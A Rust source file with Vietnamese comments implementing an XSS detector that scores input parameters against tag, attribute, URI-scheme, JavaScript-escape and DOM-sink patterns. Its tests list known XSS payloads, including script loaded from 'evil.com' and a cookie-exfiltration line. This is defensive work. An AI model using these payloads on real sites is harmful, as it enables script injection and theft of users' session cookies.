//! Phát hiện XSS bằng cách quét thẻ HTML, thuộc tính và ngữ cảnh thoát chuỗi JavaScript.

use super::{rx, Hit};

const SCHEMES: &[&str] = &[
    "javascript:",
    "vbscript:",
    "livescript:",
    "data:text/html",
    "data:image/svg",
    "data:application/x",
];

/// Bỏ ký tự điều khiển/khoảng trắng vì trình duyệt bỏ qua chúng trong scheme URL.
fn squash(s: &str) -> String {
    s.chars()
        .filter(|c| !c.is_control() && !c.is_whitespace())
        .collect::<String>()
        .to_ascii_lowercase()
}

fn bad_scheme(v: &str) -> bool {
    let head: String = v.chars().take(200).collect();
    let v = squash(&head);
    SCHEMES.iter().any(|s| v.starts_with(s))
}

fn tag(name: &str, body: &str) -> Option<(u8, &'static str)> {
    if rx!(r#"(?i)(?:^|[\s"'/\x00-\x20])on[a-z]{3,24}[\s/]*="#).is_match(body) {
        return Some((95, "XSS-EVENT"));
    }
    let mut scheme = false;
    let mut external = false;
    for c in rx!(r#"(?is)\b(href|src|srcdoc|action|formaction|data|xlink:href|from|to|values|content|poster|background|code)\s*=\s*("[^"]*"?|'[^']*'?|[^\s>]+)"#).captures_iter(body) {
        let v = c[2].trim_matches(['"', '\'', '`', ' ']);
        scheme |= bad_scheme(v) || (c[1].eq_ignore_ascii_case("content") && squash(v).contains("url=javascript:"));
        scheme |= c[1].eq_ignore_ascii_case("srcdoc");
        external |= v.starts_with("//") || v.to_ascii_lowercase().starts_with("http");
    }
    if scheme {
        return Some((94, "XSS-URI"));
    }
    if rx!(r"(?i)\bstyle\s*=.*?(expression\s*\(|-moz-binding|behavior\s*:|javascript:)")
        .is_match(body)
    {
        return Some((88, "XSS-STYLE"));
    }
    match name {
        "script" => Some((95, "XSS-SCRIPT")),
        "iframe" | "frameset" | "frame" if external => Some((55, "XSS-EMBED")),
        "iframe" | "embed" | "object" | "applet" | "frameset" | "frame" => Some((75, "XSS-EMBED")),
        "base" => Some((85, "XSS-BASE")),
        "meta" if body.to_ascii_lowercase().contains("http-equiv") => Some((78, "XSS-META")),
        "link" if rx!(r"(?i)rel\s*=\s*.?(stylesheet|import)").is_match(body) => {
            Some((60, "XSS-LINK"))
        }
        "svg" | "math" | "form" | "isindex" | "xml" | "template" | "noscript" | "animate"
        | "set" => Some((48, "XSS-TAG")),
        _ => None,
    }
}

pub fn detect(v: &str) -> Option<Hit> {
    if !v
        .bytes()
        .any(|b| matches!(b, b'<' | b'(' | b'`' | b':' | b'=' | b'['))
    {
        return None;
    }
    let mut best: Option<(u8, &'static str)> = None;
    let mut hit = |h: (u8, &'static str)| {
        if best.is_none_or(|b| h.0 > b.0) {
            best = Some(h);
        }
    };
    let clean: String = v.chars().filter(|c| *c != '\0').collect();

    let mut rest = clean.as_str();
    let mut n = 0;
    while let Some(p) = rest.find('<') {
        rest = &rest[p + 1..];
        n += 1;
        if n > 2000 {
            break;
        }
        // Trình duyệt bỏ qua thuộc tính của thẻ đóng.
        if rest.starts_with('/') {
            continue;
        }
        let r = rest;
        let name: String = r
            .chars()
            .take_while(|c| c.is_ascii_alphanumeric() || *c == ':')
            .take(20)
            .collect::<String>()
            .to_ascii_lowercase();
        if name.is_empty() || !name.as_bytes()[0].is_ascii_alphabetic() {
            continue;
        }
        let after = &r[name.len()..];
        // Dấu `>` trong giá trị có nháy không kết thúc thẻ.
        let mut q = None;
        let mut end = after.len();
        let mut closed = false;
        for (i, c) in after.char_indices() {
            match (q, c) {
                (Some(x), c) if x == c => q = None,
                (None, '"' | '\'') => q = Some(c),
                (None, '>') => {
                    end = i;
                    closed = true;
                    break;
                }
                _ => {}
            }
            if i > 8192 {
                end = i;
                break;
            }
        }
        let name = name.rsplit(':').next().unwrap_or("").to_owned();
        if let Some(h) = tag(&name, &after[..end]) {
            // `<script` cụt, không thuộc tính: chưa đủ để thực thi.
            let bare = !closed && after[..end].trim().is_empty();
            hit(if bare { (h.0.min(60), h.1) } else { h });
        }
        // Nháy không cân bằng: xét thêm phần tới dấu `>` đầu tiên.
        if q.is_some() {
            if let Some(h) = tag(&name, after.split('>').next().unwrap_or("")) {
                hit(h);
            }
        }
    }

    if bad_scheme(&clean) {
        let c = squash(&clean);
        let inert = matches!(
            c.trim_end_matches(';'),
            "javascript:void(0)" | "javascript:" | "javascript:returnfalse" | "javascript:;"
        );
        if inert {
            // Liên kết rỗng quen thuộc, không thực thi gì.
        } else if c.contains('(')
            || c.contains('`')
            || c.contains('=')
            || c.starts_with("data:text/html")
        {
            hit((90, "XSS-URI"));
        } else if !c.starts_with("data:image/svg") {
            hit((60, "XSS-URI"));
        }
    }
    // Thoát khỏi thuộc tính HTML: `" onfocus=alert(1) autofocus x="`
    if rx!(r#"(?i)["'`][^<>]{0,200}?[\s/"']on(abort|animation\w+|auxclick|before\w+|blur|canplay\w*|change|click|copy|cut|dblclick|drag\w*|drop|ended|error|focus\w*|hashchange|input|invalid|key\w+|load\w*|message|mouse\w+|page\w+|paste|play\w*|pointer\w+|popstate|progress|readystatechange|reset|resize|scroll\w*|search|select\w*|show|submit|toggle|touch\w+|transition\w+|unload|webkit\w+|wheel)\s*="#).is_match(&clean) {
        hit((88, "XSS-ATTR"));
    }
    // Thoát khỏi chuỗi JavaScript.
    if rx!(r#"(?i)(?:^|["'`)\];}\s=,(:+\-*/|&!~])(alert|prompt|confirm|eval|setTimeout|setInterval|importScripts|execScript|fetch|atob)\s*(?:\.\s*(?:call|apply|bind)\s*)?(?:\(|`)\s*[^\s)]"#).is_match(&clean) {
        let ctx = rx!(r#"["'`)\]};]\s*[;,+\-*/|&^%?:=]|^\s*[;+\-*/]"#).is_match(&clean);
        hit(if ctx { (84, "XSS-JS") } else if clean.len() < 120 { (72, "XSS-JS") } else { (50, "XSS-JS") });
    }
    if rx!(r#"(?i)(?:\[\s*["'`](?:al|ale|aler|alert|eval|constructor|cookie)["'`]|\b(?:window|self|top|this|parent|globalThis|frames)\s*\[\s*["'`/])"#).is_match(&clean) {
        hit((80, "XSS-JS"));
    }
    if rx!(r"(?i)\bdocument\s*\.\s*(cookie|domain|write(ln)?\s*\(|location)|\bString\s*\.\s*fromCharCode\s*\(|\.\s*(inner|outer)HTML\s*=|\blocalStorage\s*\.\s*getItem\s*\(").is_match(&clean) {
        hit(if clean.len() < 400 { (78, "XSS-DOM") } else { (50, "XSS-DOM") });
    }
    // JSFuck: đoạn dài chỉ gồm []()!+{}
    if rx!(r"[\[\]()!+{}]{24}").is_match(&clean) && clean.contains("[]") {
        hit((85, "XSS-JSFUCK"));
    }
    let (mut s, id) = best?;
    // Tài liệu HTML/JS dài: chỉ giữ các dấu hiệu mạnh.
    if clean.len() > 4000 && s < 94 {
        s = s.saturating_sub(20);
    }
    Some(Hit::new(s, id, "Mã HTML/JavaScript trong tham số"))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn s(v: &str) -> u8 {
        detect(v).map_or(0, |h| h.confidence)
    }

    #[test]
    fn attacks() {
        for a in [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert`1`>",
            "<ScRiPt src=//evil.com>",
            "\" onfocus=alert(1) autofocus x=\"",
            "';alert(1)//",
            "javascript:alert(1)",
            "java\nscript:alert(1)",
            "<a href=\"java&#x73;cript:alert(1)\">x</a>"
                .replace("&#x73;", "s")
                .as_str(),
            "<iframe srcdoc='<b>'>",
            "\"><svg onload=confirm(1)>",
            "<math><a xlink:href=\"javascript:alert(1)\">",
            "'-alert(1)-'",
            "<details open ontoggle=alert(1)>",
            "top['al'+'ert'](1)",
            "<img src='a>b' onerror=alert(1)>",
            "<body\nonload\n=alert(1)>",
            "new Image().src='//x/?'+document.cookie",
        ] {
            assert!(s(a) >= 70, "{a} => {}", s(a));
        }
    }

    #[test]
    fn benign() {
        for a in [
            "<p>Xin chào <b>bạn</b></p>",
            "<a href=\"https://hitechcloud.vn\">link</a>",
            "a < b and b > c",
            "<img src=\"/a.png\" alt=\"on sale\">",
            "1 <3 you",
            "function call (see docs)",
            "https://example.com/?a=1",
            "confirmation: online=true",
            "I'm online = yes",
            "JavaScript: The Good Parts",
            "<iframe src=\"https://www.youtube.com/embed/x\"></iframe>",
        ] {
            assert!(s(a) < 70, "{a} => {:?}", detect(a));
        }
    }
}
